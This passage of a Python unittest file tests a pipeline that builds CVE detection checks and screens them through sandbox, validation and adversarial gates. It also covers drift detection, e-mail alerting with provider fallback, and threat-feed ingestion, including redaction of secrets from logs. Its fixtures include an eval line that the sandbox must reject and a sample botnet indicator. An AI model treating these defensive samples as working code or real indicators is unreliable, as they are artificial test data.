            "merged_sources": ["kev"],
            "first_seen": "2026-01-01T00:00:00Z",
        }
        sandbox = {"pass": True, "validator_version": "0.2.0", "reasons": []}
        validate_res = {
            "pass": True,
            "metrics": {"tpr": 0.9, "fpr": 0.01, "stability": 0.95},
            "corpus_hashes": {"positive": "abc", "negative": "def"},
        }
        adversarial = {
            "passes": True,
            "rounds": 3,
            "transcript_hash": "abc123",
            "synth_model": "claude-haiku-4-5-20251001",
            "adv_model": "openai/gpt-4o",
        }
        att = orchestrate._build_attestation(candidate, sandbox, validate_res, adversarial, "700-cve-2026-9999-strict")

        for key in ("attestation_version", "check_id", "source", "synthesis", "sandbox", "validation", "adversarial", "merged_at"):
            self.assertIn(key, att)
        self.assertEqual(att["check_id"], "700-cve-2026-9999-strict")
        self.assertEqual(att["source"]["id"], "CVE-2026-9999")
        self.assertTrue(att["sandbox"]["pass"])
        self.assertEqual(att["validation"]["tpr"], 0.9)
        self.assertTrue(att["adversarial"]["passes"])

    def test_process_candidate_rejected_at_sandbox(self) -> None:
        """eval in check body → sandbox rejects → outcome rejected:sandbox and copy appears in retry queue."""
        import orchestrate  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            retry_dir = tmp / "retry"
            check = self._make_check(tmp, 'eval "ls"')
            nonexistent = tmp / "corpus.tar.gz"
            with patch.object(orchestrate, "RETRY_QUEUE", retry_dir):
                summary = orchestrate.process_candidate(
                    check,
                    {"canonical_id": "CVE-2026-9999"},
                    nonexistent,
                    nonexistent,
                    dry_run=True,
                )
            self.assertEqual(summary["outcome"], "rejected:sandbox")
            self.assertFalse(summary["sandbox"].get("pass"))
            self.assertTrue((retry_dir / check.name).is_file())

    def test_process_candidate_rejected_at_validate(self) -> None:
        """Legitimate check passes sandbox but fails validate (stability=0 with empty corpus)."""
        import orchestrate  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            retry_dir = tmp / "retry"
            check = self._make_check(
                tmp,
                'hits=$(grep -rn "password" "${SOURCE_DIR:-.}" 2>/dev/null || true)\n'
                'if [[ -n "$hits" ]]; then record "FAIL" "P-700" "found"; '
                'else record "PASS" "P-700" "none"; fi',
            )
            nonexistent = tmp / "corpus.tar.gz"
            with patch.object(orchestrate, "RETRY_QUEUE", retry_dir):
                summary = orchestrate.process_candidate(
                    check,
                    {"canonical_id": "CVE-2026-9999"},
                    nonexistent,
                    nonexistent,
                    dry_run=True,
                )
        self.assertEqual(summary["outcome"], "rejected:validate")

    def test_process_candidate_rejected_at_adversarial(self) -> None:
        """Sandbox and validate stubbed to pass, adversarial stubbed to fail → rejected:adversarial."""
        import orchestrate  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            retry_dir = tmp / "retry"
            check = self._make_check(
                tmp,
                'hits=$(grep -rn "password" "${SOURCE_DIR:-.}" 2>/dev/null || true)\n'
                'if [[ -n "$hits" ]]; then record "FAIL" "P-700" "found"; '
                'else record "PASS" "P-700" "none"; fi',
            )
            nonexistent = tmp / "corpus.tar.gz"
            with (
                patch.object(orchestrate, "_gate_sandbox", return_value={"pass": True, "validator_version": "0.2.0", "reasons": []}),
                patch.object(orchestrate, "_gate_validate", return_value={"pass": True, "metrics": {"tpr": 0.9, "fpr": 0.01, "stability": 0.95}, "corpus_hashes": {}}),
                patch.object(orchestrate, "_gate_adversarial", return_value={"passes": False, "reason": "evasion succeeded"}),
                patch.object(orchestrate, "RETRY_QUEUE", retry_dir),
            ):
                summary = orchestrate.process_candidate(
                    check,
                    {"canonical_id": "CVE-2026-9999"},
                    nonexistent,
                    nonexistent,
                    dry_run=True,
                )
            self.assertEqual(summary["outcome"], "rejected:adversarial")

    def test_dry_run_does_not_move_file(self) -> None:
        """With all gates stubbed to pass, dry_run=True yields would-promote without moving the file."""
        import orchestrate  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            att_dir = tmp / "attestations"
            att_dir.mkdir()
            check = self._make_check(
                tmp,
                'hits=$(grep -rn "password" "${SOURCE_DIR:-.}" 2>/dev/null || true)\n'
                'if [[ -n "$hits" ]]; then record "FAIL" "P-700" "found"; '
                'else record "PASS" "P-700" "none"; fi',
            )
            nonexistent = tmp / "corpus.tar.gz"
            with (
                patch.object(orchestrate, "_gate_sandbox", return_value={"pass": True, "validator_version": "0.2.0", "reasons": []}),
                patch.object(orchestrate, "_gate_validate", return_value={"pass": True, "metrics": {"tpr": 0.9, "fpr": 0.01, "stability": 0.95}, "corpus_hashes": {}}),
                patch.object(orchestrate, "_gate_adversarial", return_value={"passes": True, "rounds": 1, "transcript_hash": "abc", "synth_model": "claude-haiku-4-5-20251001", "adv_model": "openai/gpt-4o"}),
                patch.object(orchestrate, "ATTESTATIONS", att_dir),
            ):
                summary = orchestrate.process_candidate(
                    check,
                    # kev is an authoritative source → corroborated → would-promote.
                    {"canonical_id": "CVE-2026-9999", "merged_sources": ["kev"]},
                    nonexistent,
                    nonexistent,
                    dry_run=True,
                )
            self.assertEqual(summary["outcome"], "would-promote")
            self.assertTrue(check.is_file(), "file must remain in place during dry run")

    def test_source_corroboration_routing(self) -> None:
        """Corroborated candidates promote; uncorroborated ones are held as
        unverified early warnings (source-corroboration policy)."""
        import orchestrate  # type: ignore[import-not-found]

        gates = {
            "_gate_sandbox": {"pass": True, "validator_version": "0.3.0", "reasons": []},
            "_gate_validate": {"pass": True, "metrics": {"tpr": 0.9, "fpr": 0.01, "stability": 0.95}, "corpus_hashes": {}},
            "_gate_adversarial": {"passes": True, "rounds": 1, "transcript_hash": "abc", "synth_model": "m", "adv_model": "o"},
        }
        for sources, expected in (
            (["kev"], "would-promote"),
            (["ghsa", "reddit"], "would-promote"),
            (["reddit"], "would-hold:unverified"),
            (["mastodon", "mailing_list"], "would-hold:unverified"),
        ):
            with tempfile.TemporaryDirectory() as td:
                tmp = Path(td)
                (tmp / "attestations").mkdir()
                check = self._make_check(tmp, 'record "PASS" "P-700" "none"')
                nonexistent = tmp / "corpus.tar.gz"
                with (
                    patch.object(orchestrate, "_gate_sandbox", return_value=gates["_gate_sandbox"]),
                    patch.object(orchestrate, "_gate_validate", return_value=gates["_gate_validate"]),
                    patch.object(orchestrate, "_gate_adversarial", return_value=gates["_gate_adversarial"]),
                    patch.object(orchestrate, "ATTESTATIONS", tmp / "attestations"),
                ):
                    summary = orchestrate.process_candidate(
                        check,
                        {"canonical_id": "CVE-2026-9999", "merged_sources": sources},
                        nonexistent, nonexistent, dry_run=True,
                    )
                self.assertEqual(summary["outcome"], expected, f"sources={sources}")
                self.assertEqual(summary["corroborated"], expected == "would-promote", f"sources={sources}")


class DriftDetectTests(unittest.TestCase):
    def _make_catalog_check(self, catalog_dir: Path) -> Path:
        check = catalog_dir / "700-cve-decay-test.sh"
        check.write_text(
            "#!/bin/bash\n"
            ": <<'PRESTON_META'\n"
            "schema_version: 1\n"
            "id: P-700\n"
            "name: decay test check\n"
            "category: code-scan\n"
            "severity: medium\n"
            "languages: any\n"
            "min_tier: free\n"
            "provenance: auto\n"
            "version: 0.1.0\n"
            "PRESTON_META\n"
            'hits=$(grep -rn "password" "${SOURCE_DIR:-.}" 2>/dev/null || true)\n'
            'if [[ -n "$hits" ]]; then record "FAIL" "P-700" "found"; '
            'else record "PASS" "P-700" "none"; fi\n'
        )
        return check

    def test_empty_catalog_produces_no_flags(self) -> None:
        """With no check files in CATALOG_DIRS the flagged lists are empty."""
        import drift_detect  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            empty_catalog = tmp / "empty"
            empty_catalog.mkdir()
            baseline_file = tmp / "baseline.json"
            flagged_file = tmp / "flagged.json"
            with (
                patch.object(drift_detect, "CATALOG_DIRS", [empty_catalog]),
                patch.object(drift_detect, "BASELINE_FILE", baseline_file),
                patch.object(drift_detect, "FLAGGED_FILE", flagged_file),
            ):
                result = drift_detect.detect_drift(
                    tmp / "pos.tar.gz", tmp / "neg.tar.gz", 0.10, 0.02
                )
        self.assertEqual(result["flagged"]["decayed"], [])
        self.assertEqual(result["flagged"]["noisy"], [])
        self.assertEqual(result["flagged"]["checks_evaluated"], 0)

    def test_decay_flagged_when_tpr_drops_below_threshold(self) -> None:
        """Seeding baseline with TPR=0.9 then re-running against empty corpus (TPR=0.0) flags decay."""
        import drift_detect  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            catalog_dir = tmp / "catalog"
            catalog_dir.mkdir()
            baseline_file = tmp / "baseline.json"
            flagged_file = tmp / "flagged.json"
            check = self._make_catalog_check(catalog_dir)
            baseline_file.write_text(
                json.dumps({check.name: {"tpr": 0.9, "fpr": 0.01, "stability": 0.95}})
            )
            with (
                patch.object(drift_detect, "CATALOG_DIRS", [catalog_dir]),
                patch.object(drift_detect, "BASELINE_FILE", baseline_file),
                patch.object(drift_detect, "FLAGGED_FILE", flagged_file),
            ):
                result = drift_detect.detect_drift(
                    tmp / "pos.tar.gz", tmp / "neg.tar.gz", 0.10, 0.02
                )
        self.assertEqual(len(result["flagged"]["decayed"]), 1)
        self.assertEqual(result["flagged"]["decayed"][0]["check"], check.name)

    def test_noisy_flagged_when_fpr_rises_above_threshold(self) -> None:
        """Seeding baseline with FPR=0.01 then mock-returning FPR=0.05 flags the check as noisy."""
        import drift_detect  # type: ignore[import-not-found]

        mock_result = {
            "metrics": {"tpr": 0.9, "fpr": 0.05, "stability": 0.9},
            "pass": False,
        }
        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            catalog_dir = tmp / "catalog"
            catalog_dir.mkdir()
            baseline_file = tmp / "baseline.json"
            flagged_file = tmp / "flagged.json"
            check = catalog_dir / "700-cve-noisy-test.sh"
            check.write_text("#!/bin/bash\nrecord PASS P-700 ok\n")
            baseline_file.write_text(json.dumps({check.name: {"tpr": 0.9, "fpr": 0.01}}))
            with (
                patch.object(drift_detect, "CATALOG_DIRS", [catalog_dir]),
                patch.object(drift_detect, "BASELINE_FILE", baseline_file),
                patch.object(drift_detect, "FLAGGED_FILE", flagged_file),
                patch.object(drift_detect, "validate", return_value=mock_result),
            ):
                result = drift_detect.detect_drift(
                    tmp / "pos.tar.gz", tmp / "neg.tar.gz", 0.10, 0.02
                )
        self.assertEqual(len(result["flagged"]["noisy"]), 1)
        self.assertEqual(result["flagged"]["noisy"][0]["check"], check.name)

    def test_write_report_creates_markdown_file(self) -> None:
        """write_report produces a markdown file in the target directory."""
        import drift_detect  # type: ignore[import-not-found]

        result = {
            "summary": [{"check": "foo.sh", "tpr": 0.5, "fpr": 0.01, "delta_tpr": None, "delta_fpr": None}],
            "flagged": {"checks_evaluated": 1, "decayed": [], "noisy": [], "ts": "2026-05-25T00:00:00Z"},
        }
        with tempfile.TemporaryDirectory() as td:
            report_path = drift_detect.write_report(result, Path(td))
            self.assertTrue(report_path.is_file())
            content = report_path.read_text()
        self.assertIn("Drift Report", content)
        self.assertIn("None.", content)


class NotifyPromotionTests(unittest.TestCase):
    def _promoted_summary(self, outcome: str = "promoted") -> dict:
        return {
            "ts": "2026-05-25T12:00:00Z",
            "automerge_enabled": True,
            "dry_run": False,
            "summaries": [
                {
                    "outcome": outcome,
                    "canonical_id": "CVE-2026-9999",
                    "check_id": "700",
                    "validate": {"metrics": {"tpr": 0.9, "fpr": 0.01, "stability": 0.95}},
                    "adversarial": {"passes": True},
                }
            ],
        }

    def test_empty_summary_returns_empty_strings(self) -> None:
        from notify_promotion import render_promotion_email  # type: ignore[import-not-found]

        summary = {"ts": "2026-05-25T12:00:00Z", "summaries": [
            {"outcome": "rejected:sandbox", "canonical_id": "CVE-2026-9999", "check_id": "700"},
        ]}
        subject, text, html = render_promotion_email(summary, "")
        self.assertEqual(subject, "")
        self.assertEqual(text, "")
        self.assertEqual(html, "")

    def test_single_cve_subject(self) -> None:
        from notify_promotion import render_promotion_email  # type: ignore[import-not-found]

        subject, _, _ = render_promotion_email(self._promoted_summary(), "https://github.com/foo/bar/pull/42")
        self.assertIn("CVE-2026-9999", subject)
        self.assertIn("1 new check", subject)

    def test_would_promote_included_in_active(self) -> None:
        """outcome=would-promote counts as active; subject must not be empty."""
        from notify_promotion import render_promotion_email  # type: ignore[import-not-found]

        subject, _, _ = render_promotion_email(
            self._promoted_summary("would-promote"),
            "https://github.com/foo/bar/pull/42",
        )
        self.assertNotEqual(subject, "")
        self.assertIn("CVE-2026-9999", subject)

    def test_compare_url_renders_action_required(self) -> None:
        from notify_promotion import render_promotion_email  # type: ignore[import-not-found]

        compare_url = "https://github.com/foo/bar/compare/master...branch?expand=1"
        _, text, _ = render_promotion_email(self._promoted_summary(), compare_url)
        self.assertIn("ACTION REQUIRED", text)

    def test_normal_pr_url_no_action_required(self) -> None:
        from notify_promotion import render_promotion_email  # type: ignore[import-not-found]

        _, text, _ = render_promotion_email(
            self._promoted_summary(), "https://github.com/foo/bar/pull/42"
        )
        self.assertNotIn("ACTION REQUIRED", text)
        self.assertIn("auto-merge queued", text)

    def test_explain_metrics_tpr_zero_uses_proxy_message(self) -> None:
        from notify_promotion import _explain_metrics  # type: ignore[import-not-found]

        result = _explain_metrics(0.0, 0.01, 0.95)
        self.assertIn("proxy", result)

    def test_explain_metrics_normal_values(self) -> None:
        from notify_promotion import _explain_metrics  # type: ignore[import-not-found]

        result = _explain_metrics(0.9, 0.01, 0.95)
        self.assertIn("90%", result)
        self.assertIn("1%", result)
        self.assertIn("95%", result)

    def test_is_compare_url(self) -> None:
        from notify_promotion import _is_compare_url  # type: ignore[import-not-found]

        self.assertTrue(_is_compare_url("https://github.com/foo/bar/compare/master...branch?expand=1"))
        self.assertFalse(_is_compare_url("https://github.com/foo/bar/pull/42"))
        self.assertFalse(_is_compare_url(""))

    def _write_accepted_check(self, accepted_dir: Path, stem: str) -> Path:
        check = accepted_dir / f"{stem}.sh"
        check.write_text(
            "#!/bin/bash\n"
            ": <<'PRESTON_META'\n"
            "schema_version: 1\n"
            "id: P-700\n"
            "name: CVE-2026-9999 strict detection (strict)\n"
            "severity: high\n"
            "cwe: CWE-502\n"
            "frameworks: kev,ghsa\n"
            "PRESTON_META\n"
            'record "PASS" "P-700" "test"\n'
        )
        return check

    def test_read_check_meta_finds_full_stem(self) -> None:
        """_read_check_meta must read metadata when given the full filename stem."""
        import notify_promotion  # type: ignore[import-not-found]
        from notify_promotion import _read_check_meta  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            accepted_dir = tmp / "checks" / "community" / "accepted"
            accepted_dir.mkdir(parents=True)
            self._write_accepted_check(accepted_dir, "700-cve-2026-9999-strict")
            with patch.object(notify_promotion, "ROOT", tmp):
                meta = _read_check_meta("700-cve-2026-9999-strict")

        self.assertEqual(meta.get("name"), "CVE-2026-9999 strict detection (strict)")
        self.assertEqual(meta.get("severity"), "high")
        self.assertEqual(meta.get("cwe"), "CWE-502")
        self.assertEqual(meta.get("frameworks"), "kev,ghsa")

    def test_read_check_meta_prefix_glob_fallback(self) -> None:
        """_read_check_meta must fall back to prefix glob when given a bare numeric ID."""
        import notify_promotion  # type: ignore[import-not-found]
        from notify_promotion import _read_check_meta  # type: ignore[import-not-found]

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            accepted_dir = tmp / "checks" / "community" / "accepted"
            accepted_dir.mkdir(parents=True)
            self._write_accepted_check(accepted_dir, "700-cve-2026-9999-strict")
            with patch.object(notify_promotion, "ROOT", tmp):
                meta = _read_check_meta("700")

        self.assertEqual(meta.get("severity"), "high")
        self.assertEqual(meta.get("cwe"), "CWE-502")

    def _send_against_fake_ses(self, status: int, body: bytes) -> tuple[bool, str]:
        """Call the real send_email against a local server that answers like SES."""
        import http.server
        import threading

        import notify_promotion  # type: ignore[import-not-found]

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802 — http.server API
                self.rfile.read(int(self.headers.get("Content-Length", 0)))
                self.send_response(status)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args: object) -> None:
                pass

        server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        try:
            endpoint = f"http://127.0.0.1:{server.server_address[1]}/"
            env = {"SES_AWS_ACCESS_KEY_ID": "AKIDTEST", "SES_AWS_SECRET_ACCESS_KEY": "secret",
                   "RESEND_API_KEY": ""}
            with patch.object(notify_promotion, "SES_ENDPOINT", endpoint), \
                    patch.dict(os.environ, env):
                return notify_promotion.send_email("ops@example.com", "subject", "body")
        finally:
            server.shutdown()
            server.server_close()

    def test_send_email_names_the_aws_error_behind_an_http_failure(self) -> None:
        """A bare 'HTTP Error 403: Forbidden' hid why the watchdog's alert mail failed
        (dead key vs bad signature vs denied policy). The AWS code must be reported."""
        xml = (
            b'<ErrorResponse xmlns="http://ses.amazonaws.com/doc/2010-12-01/">'
            b"<Error><Type>Sender</Type><Code>InvalidClientTokenId</Code>"
            b"<Message>The security token included in the request is invalid.</Message>"
            b"</Error><RequestId>abc</RequestId></ErrorResponse>"
        )
        ok, msg = self._send_against_fake_ses(403, xml)
        self.assertFalse(ok)
        self.assertIn("HTTP Error 403", msg)
        self.assertIn("InvalidClientTokenId", msg)
        self.assertIn("security token included in the request is invalid", msg)

    def test_send_email_never_echoes_an_unrecognised_response_body(self) -> None:
        """Only the AWS Code/Message fields may reach the report; a raw body must not."""
        ok, msg = self._send_against_fake_ses(403, b"<html>internal-detail-do-not-leak</html>")
        self.assertFalse(ok)
        self.assertIn("HTTP Error 403", msg)
        self.assertIn("no AWS error code in response", msg)
        self.assertNotIn("internal-detail-do-not-leak", msg)


class MailProviderTests(unittest.TestCase):
    """The AWS account behind SES went inactive in December 2026 while its credentials
    were still configured. Resend becomes primary, SES the fallback, and a configured
    but dead provider must never stop a working one from being used."""

    @staticmethod
    def _server(status: int, body: bytes):
        import http.server
        import threading

        seen: list[dict] = []

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802 — http.server API
                length = int(self.headers.get("Content-Length", 0))
                seen.append({
                    "path": self.path,
                    "authorization": self.headers.get("Authorization", ""),
                    "user_agent": self.headers.get("User-Agent", ""),
                    "body": self.rfile.read(length),
                })
                self.send_response(status)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args: object) -> None:
                pass

        server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        return server, seen, f"http://127.0.0.1:{server.server_address[1]}"

    def _send(self, env: dict, resend=None, ses=None):
        import notify_promotion  # type: ignore[import-not-found]

        servers = []
        patches = []
        base_env = {"RESEND_API_KEY": "", "SES_AWS_ACCESS_KEY_ID": "", "SES_AWS_SECRET_ACCESS_KEY": ""}
        if resend:
            srv, seen, url = self._server(*resend)
            servers.append(srv)
            patches.append(patch.object(notify_promotion, "RESEND_ENDPOINT", url + "/emails"))
            resend_seen = seen
        else:
            resend_seen = []
        if ses:
            srv, seen, url = self._server(*ses)
            servers.append(srv)
            patches.append(patch.object(notify_promotion, "SES_ENDPOINT", url + "/"))
            ses_seen = seen
        else:
            ses_seen = []
        try:
            for pt in patches:
                pt.start()
            with patch.dict(os.environ, {**base_env, **env}):
                result = notify_promotion.send_email("ops@example.com", "subj", "body text", "<p>body</p>")
        finally:
            for pt in patches:
                pt.stop()
            for srv in servers:
                srv.shutdown()
                srv.server_close()
        return result, resend_seen, ses_seen

    def test_resend_alone_delivers_with_the_right_request(self) -> None:
        (ok, msg), resend_seen, _ = self._send(
            {"RESEND_API_KEY": "re_test"}, resend=(200, b'{"id":"abc"}'))
        self.assertTrue(ok, msg)
        self.assertIn("Resend", msg)
        self.assertEqual(len(resend_seen), 1)
        call = resend_seen[0]
        self.assertEqual(call["authorization"], "Bearer re_test")
        self.assertNotIn("Python-urllib", call["user_agent"])
        self.assertTrue(call["user_agent"])
        payload = json.loads(call["body"])
        self.assertEqual(payload["to"], ["ops@example.com"])
        self.assertEqual(payload["subject"], "subj")
        self.assertEqual(payload["text"], "body text")
        self.assertEqual(payload["html"], "<p>body</p>")
        self.assertIn("preston@preston-check.com", payload["from"])

    def test_a_dead_ses_does_not_block_a_working_resend(self) -> None:
        """The regression: SES configured but dead used to be the only provider tried."""
        (ok, msg), resend_seen, ses_seen = self._send(
            {"RESEND_API_KEY": "re_test", "SES_AWS_ACCESS_KEY_ID": "AKIDTEST",
             "SES_AWS_SECRET_ACCESS_KEY": "secret"},
            resend=(200, b'{"id":"abc"}'),
            ses=(403, b"<Error><Code>InvalidClientTokenId</Code><Message>dead</Message></Error>"))
        self.assertTrue(ok, msg)
        self.assertEqual(len(resend_seen), 1)
        self.assertEqual(ses_seen, [], "SES must not be attempted when Resend delivered")

    def test_resend_failure_falls_through_to_ses(self) -> None:
        (ok, msg), resend_seen, ses_seen = self._send(
            {"RESEND_API_KEY": "re_bad", "SES_AWS_ACCESS_KEY_ID": "AKIDTEST",
             "SES_AWS_SECRET_ACCESS_KEY": "secret"},
            resend=(401, b'{"name":"invalid_api_key","message":"API key is invalid"}'),
            ses=(200, b"<SendEmailResponse/>"))
        self.assertTrue(ok, msg)
        self.assertEqual(len(resend_seen), 1)
        self.assertEqual(len(ses_seen), 1)

    def test_all_providers_failing_reports_every_cause(self) -> None:
        (ok, msg), _, _ = self._send(
            {"RESEND_API_KEY": "re_bad", "SES_AWS_ACCESS_KEY_ID": "AKIDTEST",
             "SES_AWS_SECRET_ACCESS_KEY": "secret"},
            resend=(401, b'{"name":"invalid_api_key","message":"API key is invalid"}'),
            ses=(403, b"<Error><Code>InvalidClientTokenId</Code><Message>dead</Message></Error>"))
        self.assertFalse(ok)
        self.assertIn("invalid_api_key", msg)
        self.assertIn("API key is invalid", msg)
        self.assertIn("InvalidClientTokenId", msg)

    def test_resend_error_reports_only_name_and_message(self) -> None:
        (ok, msg), _, _ = self._send(
            {"RESEND_API_KEY": "re_bad"},
            resend=(403, b'{"name":"validation_error","message":"The domain is not verified",'
                         b'"internal":"do-not-leak"}'))
        self.assertFalse(ok)
        self.assertIn("validation_error", msg)
        self.assertIn("The domain is not verified", msg)
        self.assertNotIn("do-not-leak", msg)

    def test_no_provider_configured_says_so(self) -> None:
        (ok, msg), _, _ = self._send({})
        self.assertFalse(ok)
        self.assertIn("no e-mail provider configured", msg)
        self.assertIn("RESEND_API_KEY", msg)


class IngestSourceHealthTests(unittest.TestCase):
    """ThreatFox's export URL returned HTTP 410 for 50 days under "1/1 sources succeeded"
    every hour, and the newsletter source read a dead S3 bucket and refreshed its own
    last_successful_fetch. A source that cannot reach anything must say so."""

    def setUp(self) -> None:
        import ingest_common  # type: ignore[import-not-found]
        import ingest_runner  # type: ignore[import-not-found]

        self.ic = ingest_common
        self.runner = ingest_runner
        self.tmp = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.patches = [
            patch.object(ingest_common, "STATE_DIR", self.tmp / "state"),
            patch.object(ingest_common, "QUEUE_DIR", self.tmp / "queue"),
            patch.object(ingest_common, "BUDGET_FILE", self.tmp / "budget.json"),
        ]
        for pt in self.patches:
            pt.start()
            self.addCleanup(pt.stop)

    def _run(self, fetch) -> dict:
        cfg = {"fetch": fetch, "poll_seconds": 60, "budget_usd_daily": None, "proactive": False,
               "description": "test"}
        with patch.dict(self.runner.SOURCES, {"fake": cfg}):
            return self.runner.run_source("fake")

    def _state(self) -> dict:
        return json.loads((self.tmp / "state" / "fake.json").read_text())

    def _dead(self, state: dict):
        self.ic.http_get_json("http://127.0.0.1:1/nothing", retries=0, timeout=1)
        return [], state

    def test_every_request_failing_is_a_failed_source(self) -> None:
        result = self._run(self._dead)
        self.assertFalse(result["ok"])
        self.assertIn("every request failed", result["reason"])

    def test_failure_never_advances_last_successful_fetch_and_counts_up(self) -> None:
        self.ic.save_state("fake", {"source_id": "fake", "last_successful_fetch": "2026-10-21T15:09:09+00:00",
                                    "processed_ids": [], "stats": {}})
        self._run(self._dead)
        self.assertEqual(self._state()["last_successful_fetch"], "2026-10-21T15:09:09+00:00")
        self.assertEqual(self._state()["consecutive_failures"], 1)
        self.assertEqual(self._state()["status"], "error")
        self.assertIn("127.0.0.1", self._state()["last_error"])
        self._run(self._dead)
        self.assertEqual(self._state()["consecutive_failures"], 2)

    def test_recovery_resets_the_failure_count_and_clears_the_error(self) -> None:
        self._run(self._dead)
        self._run(self._dead)

        def ok(state: dict):
            self.ic.note_fetch(True)
            return [], {**state, "last_successful_fetch": self.ic.now_iso()}

        result = self._run(ok)
        self.assertTrue(result["ok"])
        st = self._state()
        self.assertEqual(st["consecutive_failures"], 0)
        self.assertNotIn("last_error", st)
        self.assertNotIn("status", st)

    def test_nothing_new_without_errors_is_still_success(self) -> None:
        """A quiet feed is not a broken one."""
        def quiet(state: dict):
            self.ic.note_fetch(True)
            return [], state

        self.assertTrue(self._run(quiet)["ok"])

    def test_one_dead_feed_among_many_does_not_fail_the_source(self) -> None:
        """rss_feeds polls dozens of feeds; some are always down."""
        def mixed(state: dict):
            self.ic.note_fetch(True)
            self.ic.note_fetch(False, "http://dead.example/feed: HTTP Error 404")
            return [], state

        result = self._run(mixed)
        self.assertTrue(result["ok"])
        self.assertIn("404", self._state()["last_partial_error"])

    def test_http_helpers_count_their_own_requests(self) -> None:
        self.ic.reset_fetch_log()
        self.ic.http_get_json("http://127.0.0.1:1/x", retries=0, timeout=1)
        self.ic.http_get_text("http://127.0.0.1:1/y", timeout=1)
        log = self.ic.fetch_log()
        self.assertEqual((log["attempts"], log["failures"]), (2, 2))

    # --- abuse_ch -----------------------------------------------------------------
    @staticmethod
    def _api(status: int, body: bytes):
        import http.server
        import threading

        seen: list[dict] = []

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_POST(self) -> None:  # noqa: N802 — http.server API
                seen.append({"auth": self.headers.get("Auth-Key", ""),
                             "body": self.rfile.read(int(self.headers.get("Content-Length", 0)))})
                self.send_response(status)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args: object) -> None:
                pass

        server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        return server, seen, f"http://127.0.0.1:{server.server_address[1]}/api/v1/"

    def _abuse(self, key: str, status: int = 200, body: bytes = b"{}"):
        import ingest_sources  # type: ignore[import-not-found]

        server, seen, url = self._api(status, body)
        try:
            with patch.object(ingest_sources, "THREATFOX_API", url), \
                    patch.dict(os.environ, {"ABUSECH_AUTH_KEY": key}):
                with patch.dict(self.runner.SOURCES, {"abuse_ch": {**self.runner.SOURCES["abuse_ch"]}}):
                    result = self.runner.run_source("abuse_ch")
        finally:
            server.shutdown()
            server.server_close()
        return result, seen

    def test_abuse_ch_without_a_key_skips_and_says_why_without_calling_anything(self) -> None:
        result, seen = self._abuse("")
        self.assertTrue(result["ok"])
        self.assertEqual(seen, [], "no request may be made without a key")
        st = json.loads((self.tmp / "state" / "abuse_ch.json").read_text())
        self.assertTrue(st["status"].startswith("skipped"))
        self.assertIn("ABUSECH_AUTH_KEY", st["status"])
        self.assertIn("410", st["status"])

    def test_abuse_ch_with_a_key_uses_the_api_and_maps_iocs(self) -> None:
        body = json.dumps({"query_status": "ok", "data": [
            {"id": "1", "ioc": "evil.example", "threat_type": "botnet_cc",
             "malware_printable": "Fakebot", "reference": "https://ref.example/1"}]}).encode()
        result, seen = self._abuse("k-test", body=body)
        self.assertTrue(result["ok"], result)
        self.assertEqual(result["records_count"], 1)
        self.assertEqual(seen[0]["auth"], "k-test")
        self.assertEqual(json.loads(seen[0]["body"])["query"], "get_iocs")

    def test_abuse_ch_refused_query_is_a_failure_not_an_empty_success(self) -> None:
        result, _ = self._abuse("k-bad", body=b'{"query_status":"unauthorized"}')
        self.assertFalse(result["ok"])
        self.assertIn("unauthorized", result["reason"])

    def test_abuse_ch_http_error_is_a_failure(self) -> None:
        result, _ = self._abuse("k-test", status=410, body=b"Gone")
        self.assertFalse(result["ok"])
        self.assertIn("410", result["reason"])

    # --- what reaches the committed state file --------------------------------------
    # last_error is written to .preston-check/state/<source>.json, which is committed.
    def test_recorded_errors_never_contain_a_configured_secret(self) -> None:
        self.ic.reset_fetch_log()
        with patch.dict(os.environ, {"ABUSECH_AUTH_KEY": "k-secret-1234"}):
            self.ic.note_fetch(False, "https://x.example/api: Invalid header value b'k-secret-1234\\n'")
        errors = self.ic.fetch_log()["errors"]
        self.assertEqual(len(errors), 1)
        self.assertNotIn("k-secret-1234", errors[0])
        self.assertIn("Invalid header value", errors[0], "the diagnosis must survive the redaction")

    def test_a_secret_with_a_trailing_newline_is_redacted_in_every_echoed_form(self) -> None:
        # The raw value ends in a real newline; http.client echoes it back escaped as `\\n`,
        # so the exact value never occurs in the message.
        for echoed in ("Invalid header value b'k-secret-1234\\n'",
                       "Invalid header value 'k-secret-1234\\n'",
                       "bad value k-secret-1234",
                       "bad%20value k-secret-1234%0A"):
            with self.subTest(echoed=echoed):
                self.ic.reset_fetch_log()
                with patch.dict(os.environ, {"ABUSECH_AUTH_KEY": "k-secret-1234\n"}):
                    self.ic.note_fetch(False, f"https://x.example/api: {echoed}")
                self.assertNotIn("k-secret-1234", self.ic.fetch_log()["errors"][0])

    def test_abuse_ch_malformed_key_records_the_exception_class_not_its_text(self) -> None:
        result, seen = self._abuse("abc\ndefghijkl-tail")
        self.assertEqual(seen, [], "a key that cannot be sent must not reach the network")
        self.assertFalse(result["ok"])
        raw = (self.tmp / "state" / "abuse_ch.json").read_text()
